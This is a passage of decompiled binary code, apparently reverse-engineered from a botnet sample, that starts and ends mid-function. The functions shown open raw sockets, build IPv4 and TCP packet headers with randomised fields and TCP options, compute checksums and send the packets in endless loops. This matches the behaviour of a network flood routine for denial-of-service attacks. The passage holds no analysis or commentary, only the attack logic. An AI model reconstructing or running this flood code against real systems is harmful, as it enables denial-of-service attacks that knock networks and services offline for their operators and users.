            uVar49 = uVar43 ^ DAT_00086868;
            local_40 = uVar43 << 0xd | uVar33 >> 0x13;
            local_3c = uVar33 << 0xd | uVar43 >> 0x13;
            uVar43 = DAT_0008687c ^ DAT_0008686c ^ DAT_00086874;
            uVar33 = DAT_00086880 + DAT_00086868 & 0xffff;
            local_2c = uVar32 ^ DAT_00086868 ^ DAT_00086870 << 0x11;
            uVar32 = uVar32 ^ DAT_00086868 ^ DAT_00086870;
          }
          else {
            local_30 = DAT_0008687c;
            local_3c = DAT_00086880;
            uVar33 = local_74;
            uVar40 = DAT_0008686c;
            uVar43 = DAT_00086874;
            uVar32 = DAT_00086870;
            local_40 = DAT_00086884;
            uVar49 = DAT_00086868;
          }
          uVar10 = FUN_0005d1a8(uVar33);
          puVar13[10] = uVar10;
          if (local_78 == 0) {
            uVar15 = local_30 ^ uVar40;
            uVar47 = uVar32 ^ local_3c;
            local_30 = uVar15 ^ (uVar43 << 0x11 | uVar32 >> 0xf);
            uVar33 = uVar43 ^ local_40;
            uVar46 = uVar47 ^ uVar49;
            local_40 = uVar47 << 0xd | uVar33 >> 0x13;
            uVar40 = uVar33 ^ uVar40;
            local_44 = uVar33 << 0xd | uVar47 >> 0x13;
            uVar33 = local_2c ^ uVar49;
            uVar43 = uVar15 ^ uVar43;
            local_2c = uVar33 ^ uVar32 << 0x11;
            uVar32 = uVar33 ^ uVar32;
            uVar33 = local_3c + uVar49 & 0xffff;
          }
          else {
            local_44 = local_3c;
            uVar33 = local_78;
            uVar46 = uVar49;
          }
          uVar10 = FUN_0005d1a8(uVar33);
          DAT_00086878 = local_2c ^ uVar46 ^ uVar32 << 0x11;
          puVar13[0xb] = uVar10;
          uVar33 = uVar32 ^ local_44;
          puVar13[0x11] = (short)local_44 + (short)uVar46;
          DAT_00086868 = uVar33 ^ uVar46;
          *(undefined4 *)(puVar13 + 0xc) = 0;
          *(undefined4 *)(puVar13 + 0xe) = 0;
          puVar13[0x13] = 0;
          DAT_00086874 = local_30 ^ uVar40 ^ uVar43;
          DAT_0008687c = local_30 ^ uVar40 ^ (uVar43 << 0x11 | uVar32 >> 0xf);
          uVar43 = uVar43 ^ local_40;
          DAT_0008686c = uVar43 ^ uVar40;
          DAT_00086884 = uVar33 << 0xd | uVar43 >> 0x13;
          DAT_00086880 = uVar43 << 0xd | uVar33 >> 0x13;
          iVar48 = iVar48 + 0x18;
          DAT_00086870 = local_2c ^ uVar46 ^ uVar32;
          puVar13[0x10] = puVar13[0x10] & 0xffaf | 0x2a0;
          iVar39 = iVar39 + 1;
          iVar12 = *(int *)(param_1 + 0xc);
        } while (iVar39 < iVar12);
      }
      do {
        if (0 < iVar12) {
          iVar39 = FUN_0005d1a8(0x28);
          iVar48 = 0;
          do {
            puVar42 = (uint *)(*(int *)(param_1 + 0x14) + iVar48 * 0x18);
            if ((char)puVar42[1] == ' ') {
              uVar51 = *puVar42;
              uVar46 = DAT_00086874;
              uVar15 = DAT_00086868;
              uVar34 = DAT_00086880;
              uVar49 = DAT_00086870;
              uVar47 = DAT_0008686c;
              uVar32 = DAT_00086878;
              uVar33 = DAT_0008687c;
              uVar14 = DAT_00086884;
            }
            else {
              bVar37 = 0x20 - (char)puVar42[1];
              uVar34 = FUN_0005d1a0(-1 << (uint)bVar37);
              uVar47 = DAT_00086884;
              uVar15 = DAT_00086880;
              uVar46 = DAT_0008687c;
              uVar49 = DAT_00086878;
              uVar43 = DAT_00086874;
              uVar40 = DAT_00086870;
              uVar33 = DAT_0008686c;
              uVar32 = DAT_00086868;
              uVar14 = puVar42[3];
              uVar51 = FUN_0005d1a0(DAT_00086880 + DAT_00086868 & ~(-1 << (uint)bVar37));
              uVar51 = uVar51 | uVar14 & uVar34;
              uVar15 = uVar40 ^ uVar15;
              uVar47 = uVar43 ^ uVar47;
              puVar42[3] = uVar51;
              *puVar42 = uVar51;
              uVar14 = uVar15 << 0xd | uVar47 >> 0x13;
              uVar34 = uVar47 << 0xd | uVar15 >> 0x13;
              uVar46 = uVar46 ^ uVar33;
              uVar47 = uVar47 ^ uVar33;
              uVar33 = uVar46 ^ (uVar43 << 0x11 | uVar40 >> 0xf);
              uVar49 = uVar49 ^ uVar32;
              uVar15 = uVar15 ^ uVar32;
              uVar32 = uVar49 ^ uVar40 << 0x11;
              uVar46 = uVar46 ^ uVar43;
              uVar49 = uVar49 ^ uVar40;
            }
            puVar13 = *(undefined2 **)(iVar29 + iVar48 * 4);
            uVar14 = uVar46 ^ uVar14;
            puVar13[2] = (short)uVar34 + (short)uVar15;
            *(uint *)(puVar13 + 8) = uVar51;
            local_40 = uVar33 ^ uVar47 ^ (uVar46 << 0x11 | uVar49 >> 0xf);
            uVar34 = uVar49 ^ uVar34;
            local_3c = uVar34 << 0xd | uVar14 >> 0x13;
            uVar40 = uVar14 << 0xd | uVar34 >> 0x13;
            uVar34 = uVar34 ^ uVar15;
            uVar43 = uVar32 ^ uVar15 ^ uVar49 << 0x11;
            uVar49 = uVar32 ^ uVar15 ^ uVar49;
            uVar14 = uVar14 ^ uVar47;
            uVar46 = uVar33 ^ uVar47 ^ uVar46;
            uVar32 = local_74;
            if (local_74 == 0) {
              uVar15 = local_40 ^ uVar14;
              uVar47 = uVar49 ^ uVar40;
              local_40 = uVar15 ^ (uVar46 << 0x11 | uVar49 >> 0xf);
              uVar32 = uVar46 ^ local_3c;
              uVar14 = uVar32 ^ uVar14;
              local_3c = uVar47 << 0xd | uVar32 >> 0x13;
              uVar33 = uVar40 + uVar34;
              uVar40 = uVar32 << 0xd | uVar47 >> 0x13;
              uVar32 = uVar43 ^ uVar34;
              uVar43 = uVar32 ^ uVar49 << 0x11;
              uVar49 = uVar32 ^ uVar49;
              uVar46 = uVar15 ^ uVar46;
              uVar32 = uVar33 & 0xffff;
              uVar34 = uVar47 ^ uVar34;
            }
            iVar12 = FUN_0005d1a8(uVar32);
            puVar13[10] = (short)iVar12;
            if (local_78 == 0) {
              uVar32 = uVar49 ^ uVar40;
              uVar15 = local_40 ^ uVar14;
              local_40 = uVar15 ^ (uVar46 << 0x11 | uVar49 >> 0xf);
              uVar33 = uVar46 ^ local_3c;
              uVar46 = uVar15 ^ uVar46;
              uVar14 = uVar33 ^ uVar14;
              local_3c = uVar32 << 0xd | uVar33 >> 0x13;
              local_44 = uVar40 + uVar34;
              uVar40 = uVar33 << 0xd | uVar32 >> 0x13;
              uVar32 = uVar32 ^ uVar34;
              uVar34 = uVar43 ^ uVar34;
              local_44 = local_44 & 0xffff;
              uVar43 = uVar34 ^ uVar49 << 0x11;
              uVar49 = uVar34 ^ uVar49;
            }
            else {
              local_44 = local_78;
              uVar32 = uVar34;
            }
            uVar33 = uVar49 ^ uVar40;
            local_3c = uVar46 ^ local_3c;
            uVar35 = local_40 ^ uVar14 ^ uVar46;
            uVar34 = uVar35 ^ (uVar33 << 0xd | local_3c >> 0x13);
            uVar47 = local_3c << 0xd | uVar33 >> 0x13;
            uVar44 = uVar43 ^ uVar32 ^ uVar49;
            uVar36 = uVar44 ^ uVar47;
            uVar33 = uVar33 ^ uVar32;
            uVar45 = uVar36 << 0xd | uVar34 >> 0x13;
            uVar15 = uVar36 ^ uVar33;
            uVar41 = uVar34 << 0xd | uVar36 >> 0x13;
            uVar34 = uVar34 ^ local_3c ^ uVar14;
            FUN_00037430(uVar41 + uVar15,uVar45 + uVar34 + (uint)CARRY4(uVar41,uVar15),0xa1,0);
            iVar16 = FUN_0005d1a8(local_44);
            puVar13[0x14] = 0x402;
            uVar47 = uVar47 + uVar33;
            *(uint *)(puVar13 + 0xc) = uVar47 & 0xffff;
            puVar13[0x11] = (short)(uVar40 + uVar32);
            puVar13[0xb] = (short)iVar16;
            iVar17 = FUN_0005d1a8(extraout_r2 + 0x514U & 0xffff);
            puVar13[5] = 0;
            *(undefined4 *)(puVar13 + 0x1a) = 0;
            *(undefined4 *)(puVar13 + 0x1c) = 0x7030301;
            *(undefined4 *)(puVar13 + 0x16) = 0xa080204;
            uVar33 = uVar43 ^ uVar32 ^ uVar49 << 0x11 ^ uVar33;
            uVar36 = uVar33 ^ uVar44;
            uVar41 = uVar36 ^ uVar41;
            uVar43 = local_40 ^ uVar14 ^ (uVar46 << 0x11 | uVar49 >> 0xf) ^ local_3c ^ uVar14;
            uVar52 = uVar43 ^ uVar35;
            uVar45 = uVar52 ^ uVar45;
            uVar14 = uVar33 ^ uVar44 << 0x11 ^ uVar15;
            uVar53 = uVar45 << 0xd | uVar41 >> 0x13;
            uVar49 = uVar14 ^ uVar36;
            uVar50 = uVar49 ^ uVar53;
            uVar15 = uVar41 ^ uVar15;
            DAT_00086868 = uVar50 ^ uVar15;
            uVar33 = uVar43 ^ (uVar35 << 0x11 | uVar44 >> 0xf) ^ uVar34;
            uVar46 = uVar33 ^ uVar52;
            uVar43 = uVar46 ^ (uVar41 << 0xd | uVar45 >> 0x13);
            DAT_0008686c = uVar43 ^ uVar45 ^ uVar34;
            uVar14 = uVar14 ^ uVar36 << 0x11 ^ uVar15;
            DAT_00086878 = uVar14 ^ uVar49 << 0x11;
            uVar33 = uVar33 ^ (uVar52 << 0x11 | uVar36 >> 0xf) ^ uVar45 ^ uVar34;
            DAT_0008687c = uVar33 ^ (uVar46 << 0x11 | uVar49 >> 0xf);
            DAT_00086874 = uVar33 ^ uVar46;
            DAT_00086880 = uVar43 << 0xd | uVar50 >> 0x13;
            DAT_00086884 = uVar50 << 0xd | uVar43 >> 0x13;
            DAT_00086870 = uVar14 ^ uVar49;
            uVar53 = uVar53 + uVar15;
            puVar13[0x15] = (short)iVar17;
            *(uint *)(puVar13 + 0x18) = uVar53;
            iVar18 = FUN_0005d280(*puVar13);
            iVar19 = FUN_0005d280(puVar13[1]);
            iVar20 = FUN_0005d280(puVar13[2]);
            iVar21 = FUN_0005d280(puVar13[3]);
            iVar22 = FUN_0005d280(puVar13[4]);
            iVar23 = FUN_0005d280(puVar13[5]);
            iVar24 = FUN_0005d280(puVar13[6]);
            iVar25 = FUN_0005d280(puVar13[7]);
            iVar26 = FUN_0005d280(puVar13[8]);
            iVar27 = FUN_0005d280(puVar13[9]);
            uVar33 = iVar18 + iVar19 + iVar20 + iVar21 + iVar22 + iVar23 + iVar24 + iVar25 + iVar26
                     + iVar27;
            if (0xffff < uVar33) {
              do {
                uVar33 = (uVar33 >> 0x10) + (uVar33 & 0xffff);
              } while (uVar33 >> 0x10 != 0);
            }
            uVar43 = *(uint *)(puVar13 + 6);
            puVar13[5] = ~(ushort)uVar33;
            uVar1 = puVar13[0xe];
            uVar2 = puVar13[0xf];
            uVar3 = puVar13[0x17];
            uVar4 = puVar13[0x1c];
            uVar5 = puVar13[0x1d];
            uVar6 = puVar13[0x10];
            uVar7 = puVar13[0x16];
            uVar8 = puVar13[0x14];
            uVar9 = puVar13[0x13];
            iVar18 = FUN_0005d1a8(*(undefined1 *)((int)puVar13 + 9));
            uVar32 = iVar39 + (uVar43 >> 0x10) + (uVar43 & 0xffff) + (uVar51 >> 0x10) +
                     (uVar51 & 0xffff) + iVar12 + iVar16 + (uVar47 & 0xffff) + (uint)uVar1 +
                     (uint)uVar2 + (uint)uVar6 + (uVar40 + uVar32 & 0xffff) + (uint)uVar9 +
                     (uint)uVar8 + iVar17 + (uint)uVar7 + (uint)uVar3 + (uVar53 & 0xffff) +
                     (uVar53 >> 0x10) + (uint)uVar4 + (uint)uVar5 + iVar18;
            if (0xffff < uVar32) {
              do {
                uVar32 = (uVar32 >> 0x10) + (uVar32 & 0xffff);
              } while (uVar32 >> 0x10 != 0);
            }
            puVar13[0x12] = ~(ushort)uVar32;
            uVar30 = FUN_0005d280(puVar13[1]);
            FUN_0005d31c(iVar11,puVar13,uVar30,0,puVar42 + 2,0x10);
            iVar12 = *(int *)(param_1 + 0xc);
            iVar48 = iVar48 + 1;
          } while (iVar48 < iVar12);
        }
        if (iVar28 != 0) {
          FUN_000630b0(iVar28);
          iVar12 = *(int *)(param_1 + 0xc);
        }
      } while( true );
    }
    FUN_00062d9c(iVar11);
  }
  FUN_0005a88c(0);
  FUN_00060528();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00040a08 @ 00040a08
// ---------------------------------------------------------

void FUN_00040a08(int param_1)

{
  ushort uVar1;
  ushort uVar2;
  ushort uVar3;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  undefined2 uVar13;
  int iVar14;
  int iVar15;
  undefined2 *puVar16;
  uint uVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  int iVar22;
  int iVar23;
  int iVar24;
  int iVar25;
  int iVar26;
  int iVar27;
  int iVar28;
  int iVar29;
  int iVar30;
  undefined4 uVar31;
  char *pcVar32;
  uint uVar33;
  uint uVar34;
  int extraout_r2;
  uint uVar35;
  uint uVar36;
  uint uVar37;
  char *pcVar38;
  int iVar39;
  uint uVar40;
  uint *puVar41;
  uint uVar42;
  uint uVar43;
  uint uVar44;
  byte bVar45;
  uint uVar46;
  uint uVar47;
  int iVar48;
  uint uVar49;
  uint uVar50;
  uint uVar51;
  uint uVar52;
  uint uVar53;
  uint uVar54;
  uint local_70;
  uint local_6c;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_38;
  uint local_34;
  uint local_30;
  uint local_2c;
  undefined4 local_28;
  
  pcVar38 = *(char **)(param_1 + 0x18);
  if (pcVar38 == (char *)0x0) {
    iVar29 = 0;
    local_6c = 0;
    local_70 = 0;
    goto LAB_00040b6c;
  }
  local_6c = 0;
  local_70 = 0;
  if (*(int *)(param_1 + 0x10) < 1) {
LAB_00040a8c:
    local_6c = 0;
    iVar29 = *(int *)(param_1 + 0x10);
    if (iVar29 < 1) goto LAB_00040af8;
LAB_00040ab4:
    iVar30 = 0;
    pcVar32 = pcVar38;
    do {
      if (*pcVar32 == '\x01') {
        if (*(undefined2 **)(pcVar38 + iVar30 * 0xc + 4) != (undefined2 *)0x0) {
          local_6c = FUN_0005d280(**(undefined2 **)(pcVar38 + iVar30 * 0xc + 4));
          goto LAB_00040af8;
        }
        break;
      }
      iVar30 = iVar30 + 1;
      pcVar32 = pcVar32 + 0xc;
    } while (iVar29 != iVar30);
    iVar29 = *(int *)(param_1 + 0x10);
    local_6c = 0;
  }
  else {
    iVar29 = 0;
    pcVar32 = pcVar38;
    do {
      if (*pcVar32 == '\0') {
        if (*(undefined2 **)(pcVar38 + iVar29 * 0xc + 4) != (undefined2 *)0x0) {
          local_70 = FUN_0005d280(**(undefined2 **)(pcVar38 + iVar29 * 0xc + 4));
          goto LAB_00040a8c;
        }
        break;
      }
      iVar29 = iVar29 + 1;
      pcVar32 = pcVar32 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar29);
    local_70 = 0;
    iVar29 = *(int *)(param_1 + 0x10);
    if (0 < iVar29) goto LAB_00040ab4;
LAB_00040af8:
    iVar29 = *(int *)(param_1 + 0x10);
  }
  if (0 < iVar29) {
    iVar30 = 0;
    pcVar32 = pcVar38;
    do {
      if (*pcVar32 == '\t') {
        if (*(undefined4 **)(pcVar38 + iVar30 * 0xc + 4) != (undefined4 *)0x0) {
          iVar29 = FUN_0005d278(**(undefined4 **)(pcVar38 + iVar30 * 0xc + 4));
          goto LAB_00040b6c;
        }
        break;
      }
      iVar30 = iVar30 + 1;
      pcVar32 = pcVar32 + 0xc;
    } while (iVar29 != iVar30);
  }
  iVar29 = 0;
LAB_00040b6c:
  iVar30 = FUN_0005aa20(*(undefined4 *)(param_1 + 0xc),4);
  if ((iVar30 != 0) && (iVar14 = FUN_0005d44c(2,3,6), iVar14 != -1)) {
    local_28 = 1;
    iVar15 = FUN_0005d34c(iVar14,0,3,&local_28,4);
    if (iVar15 != -1) {
      iVar15 = *(int *)(param_1 + 0xc);
      if (0 < iVar15) {
        iVar48 = 0;
        iVar39 = 0;
        do {
          iVar15 = *(int *)(param_1 + 0x14);
          puVar16 = (undefined2 *)FUN_0005aa20(0x5e6,1);
          *(undefined2 **)(iVar30 + iVar39 * 4) = puVar16;
          FUN_00061140(puVar16 + 5,0,0x5dc);
          uVar33 = DAT_00086868;
          puVar16[2] = (short)DAT_00086880 + (short)DAT_00086868;
          uVar42 = DAT_00086870 ^ DAT_00086880;
          DAT_00086868 = uVar42 ^ DAT_00086868;
          puVar16[4] = 0x640;
          uVar40 = DAT_00086874 ^ DAT_00086884;
          *puVar16 = 0x45;
          uVar33 = DAT_00086878 ^ uVar33;
          DAT_00086878 = uVar33 ^ DAT_00086870 << 0x11;
          uVar35 = DAT_0008687c ^ DAT_0008686c;
          DAT_00086880 = uVar40 << 0xd | uVar42 >> 0x13;
          DAT_0008687c = uVar35 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
          DAT_00086884 = uVar42 << 0xd | uVar40 >> 0x13;
          DAT_0008686c = uVar40 ^ DAT_0008686c;
          DAT_00086870 = uVar33 ^ DAT_00086870;
          DAT_00086874 = uVar35 ^ DAT_00086874;
          uVar13 = FUN_0005d1a8(0x40);
          puVar16[1] = uVar13;
          uVar13 = FUN_0005d1a8(0x4000);
          uVar31 = *(undefined4 *)(iVar15 + iVar48);
          puVar16[3] = uVar13;
          *(undefined4 *)(puVar16 + 8) = uVar31;
          uVar31 = FUN_00051bac();
          uVar33 = DAT_00086878;
          local_2c = DAT_00086878;
          *(undefined4 *)(puVar16 + 6) = uVar31;
          if (local_6c == 0) {
            uVar42 = DAT_00086870 ^ DAT_00086880;
            local_30 = DAT_0008687c ^ DAT_0008686c ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
            uVar35 = DAT_00086874 ^ DAT_00086884;
            uVar40 = uVar35 ^ DAT_0008686c;
            uVar44 = uVar42 ^ DAT_00086868;
            local_40 = uVar42 << 0xd | uVar35 >> 0x13;
            local_3c = uVar35 << 0xd | uVar42 >> 0x13;
            uVar42 = DAT_0008687c ^ DAT_0008686c ^ DAT_00086874;
            uVar35 = DAT_00086880 + DAT_00086868 & 0xffff;
            local_2c = uVar33 ^ DAT_00086868 ^ DAT_00086870 << 0x11;
            uVar33 = uVar33 ^ DAT_00086868 ^ DAT_00086870;
          }
          else {
            local_30 = DAT_0008687c;
            local_3c = DAT_00086880;
            uVar35 = local_6c;
            uVar40 = DAT_0008686c;
            uVar42 = DAT_00086874;
            uVar33 = DAT_00086870;
            local_40 = DAT_00086884;
            uVar44 = DAT_00086868;
          }
          uVar13 = FUN_0005d1a8(uVar35);
          puVar16[10] = uVar13;
          if (local_70 == 0) {
            uVar36 = local_30 ^ uVar40;
            uVar49 = uVar33 ^ local_3c;
            local_30 = uVar36 ^ (uVar42 << 0x11 | uVar33 >> 0xf);
            uVar35 = uVar42 ^ local_40;
            uVar43 = uVar49 ^ uVar44;
            local_40 = uVar49 << 0xd | uVar35 >> 0x13;
            uVar40 = uVar35 ^ uVar40;
            local_44 = uVar35 << 0xd | uVar49 >> 0x13;
            uVar35 = local_2c ^ uVar44;
            uVar42 = uVar36 ^ uVar42;
            local_2c = uVar35 ^ uVar33 << 0x11;
            uVar33 = uVar35 ^ uVar33;
            uVar35 = local_3c + uVar44 & 0xffff;
          }
          else {
            local_44 = local_3c;
            uVar35 = local_70;
            uVar43 = uVar44;
          }
          uVar13 = FUN_0005d1a8(uVar35);
          DAT_00086878 = local_2c ^ uVar43 ^ uVar33 << 0x11;
          puVar16[0xb] = uVar13;
          uVar35 = uVar33 ^ local_44;
          puVar16[0x11] = (short)local_44 + (short)uVar43;
          DAT_00086868 = uVar35 ^ uVar43;
          *(undefined4 *)(puVar16 + 0xc) = 0;
          *(undefined4 *)(puVar16 + 0xe) = 0;
          puVar16[0x13] = 0;
          DAT_00086874 = local_30 ^ uVar40 ^ uVar42;
          DAT_0008687c = local_30 ^ uVar40 ^ (uVar42 << 0x11 | uVar33 >> 0xf);
          uVar42 = uVar42 ^ local_40;
          DAT_0008686c = uVar42 ^ uVar40;
          DAT_00086884 = uVar35 << 0xd | uVar42 >> 0x13;
          DAT_00086880 = uVar42 << 0xd | uVar35 >> 0x13;
          iVar48 = iVar48 + 0x18;
          DAT_00086870 = local_2c ^ uVar43 ^ uVar33;
          puVar16[0x10] = puVar16[0x10] & 0xffbf | 0x2b0;
          iVar39 = iVar39 + 1;
          iVar15 = *(int *)(param_1 + 0xc);
        } while (iVar39 < iVar15);
      }
      do {
        if (0 < iVar15) {
          iVar39 = FUN_0005d1a8(0x2c);
          iVar48 = 0;
          do {
            puVar41 = (uint *)(*(int *)(param_1 + 0x14) + iVar48 * 0x18);
            if ((char)puVar41[1] == ' ') {
              local_34 = DAT_00086878;
              uVar51 = *puVar41;
              uVar43 = DAT_00086874;
              uVar36 = DAT_00086868;
              uVar44 = DAT_00086870;
              uVar17 = DAT_00086880;
              uVar49 = DAT_0008686c;
              uVar34 = DAT_0008687c;
              uVar37 = DAT_00086884;
            }
            else {
              bVar45 = 0x20 - (char)puVar41[1];
              uVar17 = FUN_0005d1a0(-1 << (uint)bVar45);
              uVar49 = DAT_00086884;
              uVar36 = DAT_00086880;
              uVar43 = DAT_0008687c;
              uVar44 = DAT_00086878;
              uVar42 = DAT_00086874;
              uVar40 = DAT_00086870;
              uVar35 = DAT_0008686c;
              uVar33 = DAT_00086868;
              uVar34 = puVar41[3];
              uVar51 = FUN_0005d1a0(DAT_00086880 + DAT_00086868 & ~(-1 << (uint)bVar45));
              uVar36 = uVar40 ^ uVar36;
              uVar51 = uVar51 | uVar34 & uVar17;
              uVar49 = uVar42 ^ uVar49;
              uVar37 = uVar36 << 0xd | uVar49 >> 0x13;
              uVar17 = uVar49 << 0xd | uVar36 >> 0x13;
              uVar43 = uVar43 ^ uVar35;
              uVar34 = uVar43 ^ (uVar42 << 0x11 | uVar40 >> 0xf);
              puVar41[3] = uVar51;
              uVar49 = uVar49 ^ uVar35;
              uVar44 = uVar44 ^ uVar33;
              *puVar41 = uVar51;
              local_34 = uVar44 ^ uVar40 << 0x11;
              uVar44 = uVar44 ^ uVar40;
              uVar36 = uVar36 ^ uVar33;
              uVar43 = uVar43 ^ uVar42;
            }
            uVar42 = uVar34 ^ uVar49 ^ uVar43;
            puVar16 = *(undefined2 **)(iVar30 + iVar48 * 4);
            puVar16[2] = (short)uVar17 + (short)uVar36;
            *(uint *)(puVar16 + 8) = uVar51;
            local_38 = uVar34 ^ uVar49 ^ (uVar43 << 0x11 | uVar44 >> 0xf);
            uVar17 = uVar44 ^ uVar17;
            uVar43 = uVar43 ^ uVar37;
            uVar49 = uVar43 ^ uVar49;
            uVar40 = uVar17 << 0xd | uVar43 >> 0x13;
            uVar35 = uVar43 << 0xd | uVar17 >> 0x13;
            uVar17 = uVar17 ^ uVar36;
            uVar36 = local_34 ^ uVar36;
            local_34 = uVar36 ^ uVar44 << 0x11;
            uVar36 = uVar36 ^ uVar44;
            uVar33 = local_6c;
            if (local_6c == 0) {
              uVar33 = local_38 ^ uVar49;
              uVar43 = uVar36 ^ uVar35;
              local_38 = uVar33 ^ (uVar42 << 0x11 | uVar36 >> 0xf);
              uVar44 = uVar42 ^ uVar40;
              uVar49 = uVar44 ^ uVar49;
              uVar40 = uVar43 << 0xd | uVar44 >> 0x13;
              uVar34 = local_34 ^ uVar17;
              local_34 = uVar34 ^ uVar36 << 0x11;
              uVar36 = uVar34 ^ uVar36;
              uVar42 = uVar33 ^ uVar42;
              uVar33 = uVar35 + uVar17 & 0xffff;
              uVar17 = uVar43 ^ uVar17;
              uVar35 = uVar44 << 0xd | uVar43 >> 0x13;
            }
            uVar13 = FUN_0005d1a8(uVar33);
            puVar16[10] = uVar13;
            if (local_70 == 0) {
              uVar34 = uVar36 ^ uVar35;
              uVar43 = local_38 ^ uVar49;
              uVar44 = uVar34 ^ uVar17;
              local_38 = uVar43 ^ (uVar42 << 0x11 | uVar36 >> 0xf);
              uVar33 = uVar42 ^ uVar40;
              uVar49 = uVar33 ^ uVar49;
              uVar40 = uVar34 << 0xd | uVar33 >> 0x13;
              uVar33 = uVar33 << 0xd | uVar34 >> 0x13;
              uVar42 = uVar43 ^ uVar42;
              uVar43 = local_34 ^ uVar17;
              local_34 = uVar43 ^ uVar36 << 0x11;
              uVar36 = uVar43 ^ uVar36;
              local_3c = uVar35 + uVar17 & 0xffff;
            }
            else {
              local_3c = local_70;
              uVar33 = uVar35;
              uVar44 = uVar17;
            }
            uVar35 = uVar36 ^ uVar33;
            uVar40 = uVar42 ^ uVar40;
            uVar51 = local_38 ^ uVar49 ^ uVar42;
            uVar34 = uVar51 ^ (uVar35 << 0xd | uVar40 >> 0x13);
            uVar17 = uVar40 << 0xd | uVar35 >> 0x13;
            uVar46 = local_34 ^ uVar44 ^ uVar36;
            uVar37 = uVar46 ^ uVar17;
            uVar35 = uVar35 ^ uVar44;
            uVar52 = uVar37 << 0xd | uVar34 >> 0x13;
            uVar43 = uVar37 ^ uVar35;
            uVar47 = uVar34 << 0xd | uVar37 >> 0x13;
            uVar34 = uVar34 ^ uVar40 ^ uVar49;
            FUN_00037430(uVar47 + uVar43,uVar52 + uVar34 + (uint)CARRY4(uVar47,uVar43),0xa1,0);
            iVar15 = FUN_0005d1a8(local_3c);
            puVar16[0x14] = 0x402;
            uVar17 = uVar17 + uVar35;
            *(uint *)(puVar16 + 0xc) = uVar17 & 0xffff;
            puVar16[0x11] = (short)(uVar33 + uVar44);
            puVar16[0xb] = (short)iVar15;
            iVar18 = FUN_0005d1a8(extraout_r2 + 0x514U & 0xffff);
            puVar16[5] = 0;
            *(undefined4 *)(puVar16 + 0x1a) = 0;
            *(undefined4 *)(puVar16 + 0x1c) = 0x7030301;
            *(undefined4 *)(puVar16 + 0x1e) = 0x1010222;
            *(undefined4 *)(puVar16 + 0x16) = 0xa080204;
            uVar35 = local_34 ^ uVar44 ^ uVar36 << 0x11 ^ uVar35;
            uVar37 = uVar35 ^ uVar46;
            uVar47 = uVar37 ^ uVar47;
            uVar40 = local_38 ^ uVar49 ^ (uVar42 << 0x11 | uVar36 >> 0xf) ^ uVar40 ^ uVar49;
            uVar53 = uVar40 ^ uVar51;
            uVar52 = uVar53 ^ uVar52;
            uVar49 = uVar35 ^ uVar46 << 0x11 ^ uVar43;
            uVar54 = uVar52 << 0xd | uVar47 >> 0x13;
            uVar42 = uVar49 ^ uVar37;
            uVar50 = uVar42 ^ uVar54;
            uVar43 = uVar47 ^ uVar43;
            DAT_00086868 = uVar50 ^ uVar43;
            uVar35 = uVar40 ^ (uVar51 << 0x11 | uVar46 >> 0xf) ^ uVar34;
            uVar36 = uVar35 ^ uVar53;
            uVar40 = uVar36 ^ (uVar47 << 0xd | uVar52 >> 0x13);
            DAT_0008686c = uVar40 ^ uVar52 ^ uVar34;
            uVar49 = uVar49 ^ uVar37 << 0x11 ^ uVar43;
            DAT_00086878 = uVar49 ^ uVar42 << 0x11;
            uVar35 = uVar35 ^ (uVar53 << 0x11 | uVar37 >> 0xf) ^ uVar52 ^ uVar34;
            DAT_0008687c = uVar35 ^ (uVar36 << 0x11 | uVar42 >> 0xf);
            DAT_00086874 = uVar35 ^ uVar36;
            DAT_00086880 = uVar40 << 0xd | uVar50 >> 0x13;
            DAT_00086884 = uVar50 << 0xd | uVar40 >> 0x13;
            DAT_00086870 = uVar49 ^ uVar42;
            uVar54 = uVar54 + uVar43;
            puVar16[0x15] = (short)iVar18;
            *(uint *)(puVar16 + 0x18) = uVar54;
            iVar19 = FUN_0005d280(*puVar16);
            iVar20 = FUN_0005d280(puVar16[1]);
            iVar21 = FUN_0005d280(puVar16[2]);
            iVar22 = FUN_0005d280(puVar16[3]);
            iVar23 = FUN_0005d280(puVar16[4]);
            iVar24 = FUN_0005d280(puVar16[5]);
            iVar25 = FUN_0005d280(puVar16[6]);
            iVar26 = FUN_0005d280(puVar16[7]);
            iVar27 = FUN_0005d280(puVar16[8]);
            iVar28 = FUN_0005d280(puVar16[9]);
            uVar35 = iVar19 + iVar20 + iVar21 + iVar22 + iVar23 + iVar24 + iVar25 + iVar26 + iVar27
                     + iVar28;
            if (0xffff < uVar35) {
              do {
                uVar35 = (uVar35 >> 0x10) + (uVar35 & 0xffff);
              } while (uVar35 >> 0x10 != 0);
            }
            uVar42 = *(uint *)(puVar16 + 6);
            uVar40 = *(uint *)(puVar16 + 8);
            puVar16[5] = ~(ushort)uVar35;
            uVar1 = puVar16[10];
            uVar2 = puVar16[0xf];
            uVar3 = puVar16[0xe];
            uVar4 = puVar16[0x1d];
            uVar5 = puVar16[0x10];
            uVar6 = puVar16[0x13];
            uVar7 = puVar16[0x1c];
            uVar8 = puVar16[0x14];
            uVar9 = puVar16[0x16];
            uVar10 = puVar16[0x1e];
            uVar11 = puVar16[0x17];
            uVar12 = puVar16[0x1f];
            iVar19 = FUN_0005d1a8(*(undefined1 *)((int)puVar16 + 9));
            uVar33 = iVar39 + (uVar42 >> 0x10) + (uVar42 & 0xffff) + (uVar40 >> 0x10) +
                     (uVar40 & 0xffff) + (uint)uVar1 + iVar15 + (uVar17 & 0xffff) + (uint)uVar3 +
                     (uint)uVar2 + (uint)uVar5 + (uVar33 + uVar44 & 0xffff) + (uint)uVar6 +
                     (uint)uVar8 + iVar18 + (uint)uVar9 + (uint)uVar11 + (uVar54 & 0xffff) +
                     (uVar54 >> 0x10) + (uint)uVar7 + (uint)uVar4 + (uint)uVar10 + (uint)uVar12 +
                     iVar19;
            if (0xffff < uVar33) {
              do {
                uVar33 = (uVar33 >> 0x10) + (uVar33 & 0xffff);
              } while (uVar33 >> 0x10 != 0);
            }
            puVar16[0x12] = ~(ushort)uVar33;
            uVar31 = FUN_0005d280(puVar16[1]);
